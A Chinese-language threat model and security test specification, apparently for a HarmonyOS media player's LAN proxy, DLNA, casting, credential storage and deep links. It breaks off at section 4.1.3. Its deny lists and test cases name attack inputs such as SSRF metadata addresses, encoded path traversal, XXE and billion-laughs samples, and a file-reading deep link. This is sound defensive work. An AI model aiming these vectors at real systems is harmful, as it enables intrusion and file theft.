# 93 安全威胁模型与安全测试（X-13 / X-14）

> 版本: v1.2（Phase R 研究稿 + 作者自审两轮 + 文档级独立审核；条件通过（文档级），未通过真机渗透/供应链/法务）
> 更新: 2026-11-10
> 范围: X-13（威胁模型：代理/DLNA/投屏/凭据/日志）与 X-14（安全测试用例/红队）；横向覆盖 01–13 域文档与 90/91/92/94 的安全输入。
> 不在本文: 权限矩阵与逐条 API 细节（11 章 X-01..X-12 已展开）；构建脚本（12 章）；功能实现方案（各域文档）。
> 证据基线: 本机 SDK `E:\Program Files\Huawei\DevEco Studio\sdk\default\openharmony`（API 26.0.0.105）与 `hms`；`toolchains\lib\PermissionDefinitions.json`；native `native_averrors.h`、`native_avsession_errors.h`、`net_ssl_c.h`；`@ohos.net.networkSecurity.d.ts`、`@ohos.net.socket.d.ts`、`@ohos.security.asset.d.ts`、`@ohos.xml.d.ts`。官方文档优先；无法核实项一律写“待验证”。
> 评审状态: 作者自审 2 轮 + 红队抽样 30 项为文档级；**安全/合规结论：条件通过（文档级）；未通过真机渗透/供应链/法务**。本轮文档级独立审核已执行（见 `docs/REVIEWS.md`），真机渗透/安全验收仍未执行。第 12 节列出待关闭项与 P0 关闭台账，不得把“自审/文档审核”写成“已安全/已渗透通过”。
> 证据门禁: G-E2/G-E5/G-T1/G-T2/G-T10 等仍为 OPEN，见 `docs/GATES.md`；未关闭前相关功能不得标“已完成/已验证”。

## 0. 结论摘要（先读这 16 条）

1. **本项目的安全边界不是“内网可信”，而是“LAN 比本机低一档信任”。** 代理、DLNA、投屏、Wi-Fi 传输是四个网络监听面；任何来自 LAN 的字节都按攻击者可控处理（X-08/X-09/C-12/L-18）。
2. **代理不是通用 HTTP 服务器。** 只服务预登记 `assetId`，URL 中不出现上游地址，认证先于路由，上游凭据只在本机注入；否则一律拒绝（C-05/C-12/X-08）。
3. **SSRF 的正确防线是“能力最小化”，不是黑名单。** 代理只允许“已登记源”的预解析连接；`127.0.0.1`、`169.254.169.254`、`::1`、`fc00::/7`、`fe80::/10`、组播、`0.0.0.0/8`、userinfo、`file:`/`data:` 全部拒绝；DNS 只解析一次并 pin IP（X-08）。
4. **token 是能力凭据，不是“防君子”标记。** 128-bit 随机、常量时间比较、每 cast 会话轮换、路径携带、TTL 上限 2h、空闲 90s、结束即销毁、绝不落日志/磁盘/Referer（C-12/X-08）。
5. **路径安全的标准答案是“URL 不产生文件路径”。** 文件源用预打开 fd/`openat`；确需映射时 `realpath` 前缀 + 分隔符校验，拒绝 `..`、`%2e%2e`、`%5c`、NUL、Unicode 归一化绕过（X-08/C-12）。
6. **Range 是解析器，不是“原样转发”。** 只允许单 Range，64 位整数，clamp 到 `[0,size-1]`，206/416 明确，单块 ≤8MB，超长/多重/负数拒绝；禁止用 Range 触发无界读（X-08/C-12）。
7. **DLNA 的 XML 100% 不可信。** 拒绝 `DOCDECL`/`ENTITY_REFERENCE`/外部 DTD，限大小/深度/节点/文本；`LOCATION` 必须私网且与发现来源同网段；SSDP 只做控制点、限速、不响应 M-SEARCH（X-09/N-10/C-07）。
8. **投屏只允许代理 URL。** 绝不投 `file://`/`datashare://`/`fd://`/sandbox/`smb://`/`rtsp://`；远端是潜在恶意方，会看到并可能转发 token；DRM/防盗链不做绕过（C-05/C-12/K-17）。
9. **凭据只进 Asset Store。** `DEVICE_UNLOCKED`、`SyncType.NEVER`、默认不设 `IS_PERSISTENT`；密码不进 URL/RDB/preferences/备份/日志/崩溃转储；`STORE_PERSISTENT_DATA` 默认不申请（X-05/X-01）。
10. **日志默认 private。** `%{private}` 是默认值，只有静态枚举/错误码可 `%{public}`；Native 库（FFmpeg/libcurl/libsmb2）必须转到统一 sink；Release 关 debug/coredump；诊断包导出前二次脱敏（X-06/T-08/K-10）。
11. **明文默认拒绝，LAN 例外必须双层校验。** `cleartextTraffic=false` + 应用层 `assertCleartextAllowed`；API20 没有 `5411012`/`6612007` 明文错误码，应用层是唯一可靠闸门；每次重定向重新校验 scheme/host（X-07/N-01）。
12. **深链/Open With/分享全部按恶意输入处理。** scheme/host 白名单、单次解码、参数长度/控制字符校验、不拼路径、不自动播放、不导出 DRM、分享 token 与投屏 token 隔离（X-12/G-18/G-27）。
13. **供应链是安全边界的一部分。** FFmpeg 仅 LGPL，M2 只发布 `--disable-network` base（net 变体不构建，RTSP/RTMP 默认 M3）；libsmb2 当前 pin 的源码散列与上游修复已核对，CVE-2025-57632 回归及 ASan/UBSan PDU 验证仍待 G-E2 验收，SMB 入口保持禁用；libcurl 8.23.0；SBOM + CVE 扫描阻断发布；HAP 签名与 LGPL 重链接的张力必须书面裁决（X-11/K-37/K-38/K-40）。[K-38 构建配置](12-build-native.md#k-38-libsmb2--libcurl-构建与-pin)
14. **“个人使用/内部测试”不是安全豁免。** 它降低的是合规与商店审核压力，不降低数据泄露/凭据被盗/被同网段利用的后果；对上架必须重做隐私、权限、许可、渗透评审（X-02/T-10）。
15. **没有真机就没有 D 级安全验收。** 代理吞吐/并发/2h soak、DLNA 真实设备、投屏接收端重放、Wi-Fi 传输、锁屏隐私、后台保活全部“未验收”；不得用模拟器结果签收（13/T-06）。
16. **本文只写研究，不产生“已安全”结论。** 所有控制是“设计应满足”，证据见第 5 节用例与第 6 节 E/D/C 要求；未执行项在第 10 节登记。

## 1. 口径、证据等级与安全不变量

### 1.1 证据等级（与 README/Inventory 对齐）

| 等级 | 安全验收含义 | 典型证据 | 禁止 |
|---|---|---|---|
| E | 模拟器可验证的解析/状态机/错误路径/UI/日志脱敏 | Hypium 报告、hilog 片段、截图、请求/响应抓包（模拟器网络能力待验证） | 用 E 证明真机吞吐/锁屏/生物识别/投屏 |
| D | 必须真机：LAN 监听、投屏接收端、DLNA 设备、SMB 认证、后台、锁屏、多窗口 | 设备型号/API/芯片、构建 ID、日期、执行人；pcap、iperf、`hidumper`、截图/录屏 | 模拟器代签；单次运行代替 5 次中位数 |
| C | 能力依赖：设备是否支持、系统是否拦截、第三方是否返回 | 能力探测输出、设备清单、官方文档条目 | 把“探测到”写成“已支持”；把“未复现”写成“不存在” |

安全缺陷分级（与 13/4.3 对齐并补充）：

| 级别 | 例子 | 处置 |
|---|---|---|
| P0 | 未授权拉流、任意文件读、XXE 成功、凭据进日志、投屏 token 可重放且无 TTL、Release 含测试后门、签名私钥入库 | 阻断里程碑；修复 + 回归 + 证据 |
| P1 | 路径穿越需特定编码、Range 可致单连接卡死、DLNA 设备描述可致 30s 卡顿、诊断包含文件名、cleartext 可被降级 | 本迭代修；风险接受需书面 |
| P2 | 错误文案泄露内部枚举、日志含非敏感路径片段、UI 可被同网段设备名欺骗但需用户确认 | 排期；记录 |

### 1.2 安全不变量（可测试，INV-01..INV-22）

| ID | 不变量 | 主责 ID | 验证方式 |
|---|---|---|---|
| INV-01 | 所有 LAN 监听绑定具体 Wi-Fi/Ethernet IP；禁止 `0.0.0.0`/`::` 默认监听 | X-08/C-12/L-18 | 代码审查；`hdc shell hidumper -h` 查可用服务后取 socket/fd（具体服务号待验证）；`connect` 到蜂窝 IP 失败 |
| INV-02 | 代理请求在路由前完成 token 校验；校验失败不进入 asset 查找 | X-08/C-12 | 401/404 时序与日志；无 token/错 token 用例 |
| INV-03 | 代理只路由已登记 `assetId`；请求中不出现上游 URL/路径 | X-08/C-12 | 构造任意 URL/路径返回 404/400 |
| INV-04 | token 128-bit、常量时间比较、每会话轮换、不落盘/日志/Referer | X-08/C-12 | 日志 grep、抓包、磁盘扫描、token 重放 |
| INV-05 | 上游 `Authorization`/`Cookie`/自定义鉴权头不转发给客户端 | X-08/C-12/N-08 | 抓包检查响应头；SMB/WebDAV 鉴权源 |
| INV-06 | 重定向只允许同 origin、≤2 跳、禁止 HTTPS→HTTP、禁止 userinfo | X-08/X-07 | 302/307 恶意服务端用例 |
| INV-07 | DNS 解析一次并 pin；连接使用 pin IP + 原 Host/SNI；禁止二次解析 | X-08 | DNS rebinding 用例（首次私网、二次公网） |
| INV-08 | URL 不产生文件系统路径；文件源用预打开 fd/`openat` | X-08/C-12 | 路径穿越模糊测试；代码审查 |
| INV-09 | Range 单段、64 位、clamp、206/416；多重/负数/超长拒绝 | X-08/C-12 | Range 模糊测试；4GB+ 文件 |
| INV-10 | 方法仅 GET/HEAD；无请求体；头/行/并发/速率有硬上限 | X-08/C-12/L-18 | 405/413/429 用例；慢速攻击 |
| INV-11 | cast 结束/网络丢失/应用销毁/空闲超时后端口不可达、token 失效 | C-06/C-12/X-08 | 停止后 `connect` 失败；token 401 |
| INV-12 | DLNA XML 拒绝 DTD/实体/外部引用；大小/深度/节点/文本受限 | X-09/N-10 | XXE/billion laughs/深嵌套样本 |
| INV-13 | `LOCATION` 仅 http/https、私网/同网段、无 userinfo/fragment | X-09 | 伪造 LOCATION 到 loopback/公网/重定向 |
| INV-14 | SSDP 只做控制点；不响应 M-SEARCH；发送限速、随机 jitter | X-09/N-10 | 抓包计数；伪造 1000 包 |
| INV-15 | `mediaUri` 仅代理 URL；禁止本地/文件/凭据 scheme | C-05/C-12 | 状态机断言；恶意源用例 |
| INV-16 | 凭据只在 Asset；无 `IS_PERSISTENT`（默认）；不进备份/日志/URL | X-05/X-06 | Asset 查询、备份解包、日志 grep |
| INV-17 | 日志变量默认 private；诊断包二次脱敏；Release 无 debug/coredump | X-06/T-08 | 构造敏感串抓日志；`strings` 扫描；诊断包解压 |
| INV-18 | 明文默认拒绝；LAN 例外经系统配置 + 应用 allowlist；重定向重校验 | X-07/N-01 | HTTP 远程/局域网/重定向用例 |
| INV-19 | 深链/Want 在产生副作用前完成校验；无 `file://`、无 userinfo、无 CRLF | X-12/G-27 | 模糊测试；`hdc shell aa start` |
| INV-20 | 供应链 pin + SBOM + CVE 扫描；无 GPL/nonfree/network（除裁决变体） | X-11/K-37/K-38 | `avcodec_configuration()`、`readelf`、`syft`/`grype` |
| INV-21 | 测试钩子/后门只在 debug/ohosTest；Release 可证明不包含 | T-15/K-40 | Release 源码扫描 + 产物字符串扫描 |
| INV-22 | 隐私锁/儿童模式的隐藏项在所有出口（列表/搜索/历史/缩略图/备份/日志）一致 | X-03/X-04/L-14 | 六出口用例；grep 路径 |

## 2. 系统、资产与攻击面

### 2.1 资产（在 11/1 基础上补充“完整性与可用性”）

| 资产 | 存放 | 泄露 | 篡改 | 丢失/不可用 | 关键 ID |
|---|---|---|---|---|---|
| SMB/WebDAV/FTP/SFTP 密码、Bearer token | Asset Store | 横向访问 NAS | 连接被劫持 | 无法播放网络源 | X-05/N-08/N-09/N-11 |
| 应用锁 PIN verifier | Asset Store | 隐私库被打开 | 锁被绕过 | 用户被锁在外 | X-03/X-04 |
| 投屏/Wi-Fi 传输 token | 内存/会话表 | LAN 未授权拉流/上传 | 内容被替换 | 投屏/传输失败 | C-12/X-08/L-18 |
| 播放 URL/headers | preferences/RDB（脱敏） | 内网地址/签名参数 | 历史被污染 | 续播失败 | N-05/P-10/L-08 |
| 媒体文件/字幕/缩略图 | 沙箱 | 隐私内容 | 内容被替换 | 播放入口失效 | L-01..L-04/L-14/S-05 |
| 代理上游 fd/连接 | 内存 | 任意文件读 | 越权读取 | 投屏中断 | C-05/X-08/K-03 |
| DLNA 设备描述/DIDL | 内存/缓存 | XXE/SSRF | UI 欺骗 | 设备不可用 | N-10/C-07/X-09 |
| 日志/诊断包 | 沙箱/用户分享 | 路径/URL/用户名/令牌 | 诊断误导 | 无法定位 | X-06/T-08/G-14 |
| 深链/分享参数 | Want/URI | 任意文件读/开放重定向 | 凭据注入 | 打开失败 | X-12/G-18/G-27 |
| 签名材料/构建产物 | CI secret/仓库 | 伪造更新 | 供应链投毒 | 无法安装 | K-40/X-11 |

### 2.2 数据流与信任边界（文字版）

```
[不可信媒体/字幕/字体] -> 解析器(02/05/07) -> 沙箱
[不可信远程服务器/CDN] -> TLS/HTTP(libcurl/AVPlayer) -> 播放器 -> Surface/音频
[不可信 LAN 设备] -> SSDP/SOAP/XML(DLNA) -> 设备模型 -> UI 确认 -> 代理 URL -> 播放器/接收端
[同网段攻击者] -> 代理/Wi-Fi 传输监听 -> token 校验 -> assetId -> fd/上游 -> HTTP 响应
[任意应用] -> Want/深链/分享 -> 校验/确认 -> 播放器/文件
[投屏接收端(不可信)] -> mediaUri(GET/HEAD/Range) -> 代理 -> 上游
[应用自身] -> Asset/RDB/preferences/日志 -> 系统服务/用户
[CI/供应链] -> .so/HAP/SBOM -> 安装包
```

信任级别：本机应用沙箱（较高，但仍防注入/越权）> 系统 Picker/Asset/UserAuth/AVSession（系统 UI，返回值仍需校验）> 用户主动确认的 LAN 源（中）> 任意 LAN 设备/同网段攻击者（低）> 远程服务器/投屏接收端（低）> 任意应用（低）。

### 2.3 攻击者画像

| ID | 攻击者 | 能力 | 主要目标 | 入口 |
|---|---|---|---|---|
| A1 | 同网段被动/主动攻击者 | ARP/DNS 欺骗、端口扫描、重放、洪泛 | 代理拉流、token、凭据、DoS | X-08/C-12/L-18 |
| A2 | 恶意 DLNA 设备 | 伪造 SSDP、恶意 XML、LOCATION 指向任意地址 | XXE/SSRF/UI 欺骗 | X-09/N-10/C-07 |
| A3 | 恶意投屏接收端 | 读取/转发 mediaUri、构造 Range/路径、拒绝服务 | 拉流、token 复用、上游探测 | C-05/C-12 |
| A4 | 恶意媒体/字幕/字体包 | 构造畸形容器/XML/字体 | 解析器 RCE/DoS/任意文件读 | K-26/S-13/S-14/L-17 |
| A5 | 恶意应用 | 构造任意 Want/深链/分享 | 任意文件读、凭据注入、开放重定向 | X-12/G-27/G-18 |
| A6 | 恶意/被劫持服务器 | 302、TLS 降级、DNS rebinding、超大响应 | 中间人、SSRF、凭据泄露 | X-07/N-01/N-06/X-08 |
| A7 | 物理接触者/内鬼 | 解锁设备、读沙箱备份、看诊断包 | 隐私内容、凭据 | X-03/X-04/X-05/T-08 |
| A8 | 供应链攻击者 | 污染依赖/构建/签名 | 任意代码执行 | X-11/K-37/K-38/K-40 |

### 2.4 攻击面登记表

| 面 | 暴露条件 | 功能 ID | 攻击者 | 主要控制 | 证据 |
|---|---|---|---|---|---|
| LAN HTTP 代理 | 投屏时启动；绑定 LAN IP | C-05/C-12/X-08/N-07/K-03 | A1/A3/A6 | token/assetId/DNS pin/路径 fd/Range/并发/停服 | SEC-001..020 |
| DLNA 控制点 | 用户打开“局域网设备” | N-10/C-07/X-09 | A2 | XML 禁 DTD/LOCATION 校验/SSDP 限速/确认 | SEC-021..030 |
| DLNA server | M3 默认关闭 | C-15 | A1 | 只读/私网/限速/路径规范化 | SEC-021..030（M3 另列） |
| 投屏控制 | 用户点投屏 | C-04/C-05/C-06 | A3 | 系统 picker/mediaUri 代理/回滚/能力探测 | SEC-031..036 |
| Wi-Fi 传输 | 页面可见时 | L-18 | A1 | 具体 IP/token/TTL/来源限制/上传校验 | SEC-069..072 |
| 网络播放 | 用户打开 URL/协议 | N-01..N-14 | A6 | TLS/cleartext/重定向/headers/SSRF 预检 | SEC-045..052 |
| 本地文件/Picker | 用户选择 | L-01..L-07/L-14 | A4/A7 | Picker 授权/沙箱复制/路径校验/隐私过滤 | SEC-061..068 |
| 深链/Open With/分享 | 任意应用可触发 | X-12/G-18/G-27 | A5 | scheme/host 白名单/确认/无 file:// | SEC-053..060 |
| 媒体解析 | 打开任意文件 | K-26/K-25/S-01..S-14 | A4 | 限深/限长/禁实体/字体沙箱/流式 | SEC-061..068 |
| 后台/通知/锁屏 | 播放中 | A-13/C-02/C-08/C-11/X-03 | A7 | 隐私模式/元数据开关/锁屏遮罩 | SEC-073..076 |
| 测试/诊断 | 用户导出 | T-08/T-15 | A7 | 二次脱敏/无后门/不自动上传 | SEC-041/042/075/076 |
| 供应链 | 安装/更新 | X-11/K-37..K-40 | A8 | pin/SBOM/CVE/签名/CI secret | SEC-077..080 |

## 3. STRIDE 威胁登记（TH-01..TH-52）

> 说明：`S`=Spoofing，`T`=Tampering，`R`=Repudiation，`I`=Information disclosure，`D`=DoS，`E`=Elevation of privilege。每条威胁必须有“预防控制 + 检测控制 + 残余风险”，否则不算闭环。

### 3.1 LAN 代理（C-05/C-12/X-08/N-07/K-03）

| ID | STRIDE | 场景 | 影响 ID | 预防控制 | 检测控制 | 残余 |
|---|---|---|---|---|---|---|
| TH-01 | S/E | 无 token/猜 token 直接拉流 | C-12/X-08 | 128-bit token；校验先于路由；常量时间比较；401 | 401 计数；异常 IP 速率 | token 在 path 可能进接收端日志；TTL 限制 |
| TH-02 | S | 接收端/同网段重放旧 token | C-12/X-08 | 每 cast 轮换；TTL ≤2h；空闲 90s；结束销毁 | 旧 token 401；会话表审计 | 会话内重放不可区分（能力凭据本质） |
| TH-03 | E | 登记源 URL 指向内网/元数据；302 到内网 | X-08/C-05 | 登记时 scheme/host 校验；DNS pin；同 origin ≤2；禁降级 | 拒绝计数；上游连接日志（脱敏） | 用户主动添加的 LAN 源本身可信度低 |
| TH-04 | E | DNS rebinding：首次私网、二次公网 | X-08 | 只解析一次并 pin；连接用 pin IP；禁二次解析 | 解析次数断言；异常 CIDR 告警 | 系统 DNS 缓存投毒不在应用控制内 |
| TH-05 | I | `..`/`%2e%2e`/`%5c`/NUL/Unicode 读任意文件 | X-08/C-12 | URL 不产生路径；fd/`openat`；realpath 前缀+分隔符 | 400/404；fuzz 语料 | 文件系统大小写/Unicode 差异 |
| TH-06 | D | 超长 Range/多重 Range/负数/慢读 | X-08/C-12 | 单 Range、64 位、clamp、单块 ≤8MB、写超时 | 416/400；连接时长 | 大文件 seek 放大 |
| TH-07 | D | 并发连接/fd 耗尽 | X-08/C-12 | 每 token 4、全局活动 4、socket 硬顶 16（含 draining）、会话空闲 90s | `hidumper` fd 计数；429 | 恶意接收端可占满 4 活动连接 |
| TH-08 | T | 请求走私/absolute-form/Host 混淆 | X-08 | 只接受 origin-form；忽略 Host；请求行 ≤4KB；头 ≤8KB/64 个 | 400；请求语法 fuzz | 自研 HTTP 解析器 bug |
| TH-09 | I | 上游 `Authorization`/`Cookie` 回显或进日志 | X-08/C-12 | 剥离；响应头白名单；日志 private | 抓包；日志 grep | 上游错误体可能含敏感信息，禁止透传 |
| TH-10 | I | 投屏结束代理仍在监听 | C-06/C-12/X-08 | 状态机停服；netLost/onDestroy/空闲触发；关闭 listener/所有 socket | 停止后 connect 失败；token 401 | 进程被杀后端口 TIME_WAIT 残留（不可达） |
| TH-11 | E | 绑 `0.0.0.0` 暴露到蜂窝/其他网卡 | X-08/L-18 | 绑定具体 LAN IP；默认关 IPv6 listener | `getConnectionProperties` 校验 bearer；端口扫描 | 多网卡/热点切换 |
| TH-12 | I | 错误响应回显内部路径/上游 URL | X-08 | 统一错误码；不回显内部异常 | 构造错误；响应体检查 | 调试构建可能泄露，Release 必须一致 |

### 3.2 DLNA（N-10/C-07/C-15/X-09）

| ID | STRIDE | 场景 | 影响 ID | 预防控制 | 检测控制 | 残余 |
|---|---|---|---|---|---|---|
| TH-13 | I | 设备描述/SOAP 外部实体读文件 | X-09/N-10 | `supportDoctype:false`；预扫描拒 `<!DOCTYPE`/`<!ENTITY`；禁 XInclude | XXE 样本；文件读取探针 | 解析器默认行为待实测 |
| TH-14 | D | billion laughs/深嵌套/超大 XML | X-09 | 1MB/4MB、深度 32、节点 1 万、文本 64KB | 超限中止计数 | 合法大 DIDL 被误伤 |
| TH-15 | E | `LOCATION` 指向 loopback/公网/元数据 | X-09 | 私网/同网段、无 userinfo、http/https、0 重定向 | 拒绝计数；来源 IP 展示 | 用户手动添加的固定 IP |
| TH-16 | S/D | SSDP 伪造/放大/洪泛 | X-09/N-10 | 只做控制点；不响应 M-SEARCH；每 2s 1 次、3s 窗口、jitter；≤100 设备 | 抓包计数；响应来源校验 | 企业/酒店网络禁组播 |
| TH-17 | S | 恶意设备名/图标/描述 UI 欺骗 | N-10 | 纯文本渲染；不加载远程图标；显示来源 IP；首次确认 | UI 检查；无 HTML | 用户仍可能误点 |
| TH-18 | T | `controlURL` 跨 origin 控制 | X-09 | 与 LOCATION 同 origin；动作白名单 8 个 | 拒绝日志 | 设备实现不规范 |
| TH-19 | I | M3 DLNA server 暴露目录/文件 | C-15 | 默认关闭；只读；私网单播；路径规范化；无目录列表 | 端口扫描；目录请求 404 | 无认证本质 |

### 3.3 投屏（C-04/C-05/C-06/C-12/K-17）

| ID | STRIDE | 场景 | 影响 ID | 预防控制 | 检测控制 | 残余 |
|---|---|---|---|---|---|---|
| TH-20 | I | mediaUri 泄露本地路径/凭据 | C-05/C-12 | 只投代理 URL；URL 只含 token+assetId；不投 file/datashare/smb | 状态机断言；抓包 | 接收端可能记录 URL |
| TH-21 | S | 接收端转发 token 给第三方 | C-12 | TTL/并发/结束即停/不绑定 IP（Cast+ 不可预知） | 并发异常；401 | 会话内转发不可防 |
| TH-22 | I | HLS 分片绕过 token 直连上游 | C-05 | 重写 manifest 所有分片 URL；分片也走 token；禁跨 origin 未登记 | 分片请求审计 | 绝对 URL/密钥 URI 处理 |
| TH-23 | S | 投到恶意/伪造接收端 | C-04/C-07 | 系统 picker；设备能力探测；用户确认；不自动投 | 设备名/IP 展示 | 系统 picker 过滤边界 |
| TH-24 | E | 尝试 DRM/HDCP 绕过 | K-17/C-05 | DRM 禁止投屏；不转码/不剥离；能力不支持明确提示 | 能力探测；错误码 | 用户用其他工具绕过 |
| TH-25 | I | 投屏字幕/音轨不上屏但误以为上屏 | C-05 | UI 明示；不承诺字幕 | 文案检查 | 产品预期 |

### 3.4 凭据、日志、TLS（X-05/X-06/X-07/N-08/N-09/N-11）

| ID | STRIDE | 场景 | 影响 ID | 预防控制 | 检测控制 | 残余 |
|---|---|---|---|---|---|---|
| TH-26 | I | 密码进 URL/history/日志/分享 | X-05/X-06/N-08 | 凭据只进 header/Asset；URL 去 userinfo；日志 private | 日志/历史 grep；分享 URI 检查 | 用户手动粘贴带凭据 URL |
| TH-27 | I | `IS_PERSISTENT` 导致卸载后残留 | X-01/X-05 | 默认不申请 `STORE_PERSISTENT_DATA`；不设 IS_PERSISTENT | Asset 查询；卸载重装 | 用户显式开启“卸载保留” |
| TH-28 | I | Native 库 stderr/verbose 绕过 HYLog | X-06/K-16/K-37/K-38 | FFmpeg `av_log_set_callback`；curl 禁 verbose；libsmb2 关 debug | Release 日志抓取 | 第三方库内部 printf |
| TH-29 | I | coredump 含内存密码/URL | X-06 | 不申请 `ALLOW_COREDUMP`；`setrlimit(RLIMIT_CORE,0)`；Release 去符号 | 崩溃后文件扫描 | 系统策略覆盖待验证 |
| TH-30 | T | HTTPS→HTTP 降级/开放重定向 | X-07/N-01/N-06 | 逐跳校验；禁降级；跨 host 确认；`maxRedirects` | 302 用例；最终 URL 记录 | AVPlayer 重定向上限不可配 |
| TH-31 | S | 证书错误被“忽略”绕过 | X-07 | 无全局忽略；按 host pin；不做“永久忽略” | 证书错误用例；UI 检查 | 用户导入恶意 CA |
| TH-32 | S | AVPlayer 无 pinning，被系统 CA 欺骗 | X-07 | 高风险源走 loader/libcurl + pin；AVPlayer 能力待验证 | 自签/错域名用例 | 系统信任库不可控 |
| TH-33 | I | 诊断包含 PII/文件名/URL query | X-06/T-08 | 二次正则扫描；默认不导出文件名；manifest `redactionVersion` | 解包扫描；自动化断言 | 用户主动分享 |

### 3.5 深链、Open With、分享（X-12/G-18/G-27）

| ID | STRIDE | 场景 | 影响 ID | 预防控制 | 检测控制 | 残余 |
|---|---|---|---|---|---|---|
| TH-34 | I | `hyplayer://open?url=file:///...` 任意文件读 | X-12/G-27 | scheme/host 白名单；深链拒绝 `file://`；单次解码；不拼路径 | 模糊测试；`aa start` | Want 系统授权文件 |
| TH-35 | T | userinfo/CRLF/NUL/双重编码注入 | X-12 | 拒绝 userinfo；控制字符；长度 ≤4096；单次 decode | 模糊测试 | 解析库差异 |
| TH-36 | I | 分享复用投屏 token | G-18/X-12 | 分享 token 一次性、短 TTL、与投屏 token 隔离 | token 作用域断言 | 用户转发链接 |
| TH-37 | I | DRM/隐私内容被导出/截图 | P-14/P-18/X-12 | DRM 禁止；隐私锁遮罩；`setWindowPrivacyMode` | 能力探测；UI 检查 | 系统截图/录屏 |
| TH-38 | S | 自定义 scheme 被抢注 | X-12/G-27 | 无域名时不承诺 App Linking；显示来源；确认 | 多应用测试 | 系统行为待验证 |

### 3.6 供应链与媒体解析（X-11/K-26/S-13/S-14/L-17）

| ID | STRIDE | 场景 | 影响 ID | 预防控制 | 检测控制 | 残余 |
|---|---|---|---|---|---|---|
| TH-39 | E/D | FFmpeg 已知 CVE（TLS/HLS/RTSP/MP4） | X-11/K-37/K-16 | 禁网 base，容器限深，RTSP 自研上限。[K-37 构建配置](12-build-native.md#k-37-ffmpeg-lgpl-构建配置) | SBOM/CVE 扫描、样本回归 | 0-day，RTSP net 变体待复核 |
| TH-40 | E | libsmb2 CVE-2025-57632 堆越界 | X-10/K-38 | 源码锁定及上游修复已核对，覆盖回归待验。SMB 禁用直到 G-E2 关闭 | 版本/符号；fuzz | NTLMv2 实现依赖 |
| TH-41 | E | libcurl 协议/CVE 面 | X-11/K-38 | 8.23.0；关闭未用协议；不加载 netrc；TLS 校验 | `curl -V`；SBOM | 新 CVE 速度 |
| TH-42 | D/I | 恶意 MP4/MKV/TS 解析崩溃/OOM | K-26/K-25 | 64KB 前缀 + 偏移；box/EBML 深度/大小上限；流式；不按不可信 size 分配 | fuzz；超时；内存上限 | 合法超大文件 |
| TH-43 | E/I | 恶意字幕/字体（XXE/FreeType） | S-13/S-14 | 10MB 上限；拒 DTD/实体；ASS 字体 M1 忽略；libass 沙箱/内存；FreeType 更新 | fuzz；字体样本；ASan | 字体授权/兼容 |
| TH-44 | T/I | M3U/PLS/NFO 路径穿越/SSRF | L-13/L-17 | 路径不直接 `fs.open`；URL 白名单；NFO 禁实体；条数/行长上限 | 恶意样本；模糊测试 | 用户导入来源不可控 |
| TH-45 | T | 备份/字幕 zip-slip | L-20/S-15 | 输出路径规范化；拒绝 `..`/绝对路径；不覆盖 | zip-slip 样本 | 第三方解压库行为 |

### 3.7 播放内核、应用外壳、测试设施（跨域）

| ID | STRIDE | 场景 | 影响 ID | 预防控制 | 检测控制 | 残余 |
|---|---|---|---|---|---|---|
| TH-46 | I | fd/loader 被 confused deputy 读越权文件 | K-03/N-07 | FD 所有权单一；探测独立 open/dup；关闭顺序；generation | 1000 次 open/close；fd 计数 | 竞态 |
| TH-47 | I | 错误态/信息面板泄露路径/token | K-10/G-14/G-15 | 错误码白名单；诊断脱敏 | 错误注入；grep | 第三方错误串 |
| TH-48 | I | PiP/锁屏/通知泄露标题/封面 | C-09/C-10/A-13/X-03 | 隐私模式；元数据开关；锁屏遮罩；PiP 不显示敏感 UI | 真机截图；多任务缩略图 | 系统行为差异 |
| TH-49 | T | `wantParam` 状态恢复注入 | G-21/G-27 | 恢复时重新校验；不恢复凭据；单飞队列 | 恶意 wantParam；重启 | 系统恢复数据 |
| TH-50 | I | 多窗口/折叠下隐私遮罩未覆盖 | C-17/C-18/X-03 | 每窗口独立遮罩；全屏 overlay | 多窗口/折叠测试 | 系统分屏 |
| TH-51 | E | Release 含测试钩子/后门 | T-15/K-40 | 条件编译；Release 扫描；CI 断言 | `strings`；源码扫描 | 构建配置错误 |
| TH-52 | S | 签名私钥入库/CI secret 泄露 | K-40/X-11 | secret 注入；不入库；最小权限 | CI 日志扫描；仓库扫描 | 开发者本机 |

## 4. 关键控制的可执行规格

> 本节是“实现时必须满足的数值/顺序”，不是原则。与 11 章重叠处，以本节作为**安全测试口径**；功能实现仍以 11 章为主。发现冲突见 6.5。

### 4.1 LAN 代理（C-05/C-12/X-08）

#### 4.1.1 生命周期与绑定

```
Idle -> Starting -> Serving -> Draining -> Stopped
         |            |           |
         +-> Failed   +-> Stopping+-> Failed(可重试一次)
```

- 启动前置：`PrivacyGate` 同意网络；`connection.getDefaultNet()`；`getConnectionProperties()` 的 `linkAddresses` 选 IPv4；`bearerTypes` 含 `WIFI`/`ETHERNET` 且不含 `CELLULAR`；否则拒绝启动并提示“请连接 Wi-Fi”。
- 绑定：投屏 `TCPSocketServer.listen({address:<LAN IP>, port:<ephemeral>})`；**禁止 `0.0.0.0`**；IPv6 listener 默认关闭（`fc00::/7`/`fe80::/10` 待验证）。本地 AVPlayer 回环消费另开仅 bind `127.0.0.1` 的独立 listener，不复用投屏监听。
- 端口：49152–65535 随机；占用重试 3 次；仍失败 → 不投屏、保持本地、记录脱敏日志。
- 关闭：先 stop accepting → 关闭所有连接 → 取消定时器 → `close()` listener → 释放 fd → 清 token/allowlist；顺序不可反。
- 自动停止：cast 结束、`connection.on('netLost')`、`onDestroy`、用户停止、空闲 90s（无活动连接 + 无请求）、硬 TTL 2h。
- 崩溃恢复：进程重启后不恢复旧 token/端口；旧 URL 必须失效。

#### 4.1.2 Token

| 项 | 规格 | 理由/测试 |
|---|---|---|
| 生成 | `cryptoFramework.createRandom().generateRandomSync(16)`；Base64URL 无 padding（22 字符） | 128-bit 熵；SEC-001 |
| 存放 | 仅内存会话表；不写 preferences/RDB/文件 | SEC-004 磁盘扫描 |
| 比较 | 常量时间；长度先校验；失败统一 401 | 防时序；SEC-003 |
| 作用域 | 每 cast 会话一个；每 asset 一个子路径；不复用分享 token | 防横向；SEC-029 |
| TTL | 硬上限 2h（与 09 C-05/C-12 对齐）；空闲 90s | 11 章已按 F-01 统一为 2h（文档级；G-T10 证据仍 OPEN） |
| 轮换 | 每次 cast 新建；失败重投也新建 | SEC-030 |
| 日志 | 永不打印；错误响应不含 token | SEC-004/005 |
| 传输 | path（`/s/<token>/<assetId>/<sanitized-name>`，ADR-004）；不使用 query 以免进 Referer/日志 | F-02 文档已统一；11/09/ADR-004 同口径 |

#### 4.1.3 请求解析与路由

